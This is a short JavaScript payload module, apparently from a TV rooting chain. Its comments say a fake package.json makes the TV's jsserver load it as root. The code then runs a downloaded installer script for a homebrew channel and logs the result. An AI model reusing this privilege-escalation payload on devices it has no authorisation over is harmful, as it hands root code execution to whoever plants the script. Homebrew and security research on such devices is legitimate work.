// the "service" that the jsserver vulnerability runs as root
// 
// the fake package.json next to this file makes the TV's unified service server
// believe this is a service it should load, so it runs this main.js with
// jsserver's own root privileges - and all we do is start the installer script
//
// the run reported on /tmp/jsbro2-service.log, which the installer script
// pushes to the launcher along with its own logs

const child_process = require("child_process");
const fs = require("fs");

function log(message) {
	console.log(message);
	fs.appendFileSync("/tmp/jsbro2-service.log", message + "\n");
}

function run() {
	log("running as uid " + process.getuid() + " - the jsserver exploit worked");
	try {
		log("starting /media/internal/downloads/install-hbchannel.sh");
		child_process.execFileSync("/bin/sh", ["/media/internal/downloads/install-hbchannel.sh"]);
		log("install-hbchannel.sh finished");
	} catch (err) {
		log("install-hbchannel.sh failed: " + err.message);
	}
}

module.exports = { run: run };
